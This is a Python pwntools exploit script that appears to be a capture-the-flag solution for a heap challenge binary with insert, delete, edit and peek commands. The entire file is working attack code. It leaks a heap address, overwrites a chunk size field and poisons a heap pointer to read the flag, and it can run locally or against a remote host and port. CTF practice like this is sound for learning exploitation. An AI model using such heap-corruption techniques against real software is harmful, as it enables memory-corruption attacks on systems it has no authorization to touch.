from pwn import *
import sys
import os
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

os.environ['SHELL'] = '/bin/sh'

_path = "./chall_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def insrt(msg):
    sla(b': ', b'insert')
    sla(b': ', msg)

def delete():
    sla(b': ', b'delete')

def peek():
    sla(b': ', b'peek')

def edit(msg):
    sla(b': ', b'edit')
    sa(b': ', msg)

def cnt():
    sla(b': ', b'count')

def ext():
    sla(b': ', b'quit')

def main():
    insrt(b'\x7f')
    for i in range(3):
        insrt((0x72 - i).to_bytes(1, 'little'))
    for i in range(3):
        delete()
    for i in range(10):
        insrt(b'\xff' * 0x77)
    edit(b'\x7f' * 0x20)
    peek()
    chall.recvuntil(b'\x7f' * 0x20)
    heap_leak = int.from_bytes(chall.recv(6), 'little')
    log.info(f"Heap leak: {hex(heap_leak)}")
    edit(b'\x7f' * 0x18 + p(0x461))
    insrt(b'\x70')
    delete()
    flag = heap_leak - 0x120
    insrt(b'\x70' * 0x20 + p(flag))
    insrt(b'\xff')
    insrt(b'\x60')
    edit(b'\x60' * 0x20)
    peek()
    chall.recvuntil(b'\x60' * 0x20)
    log.info(f"Flag: {chall.recvuntil(b'}').decode()}")
    check()

if __name__ == "__main__":
    main()
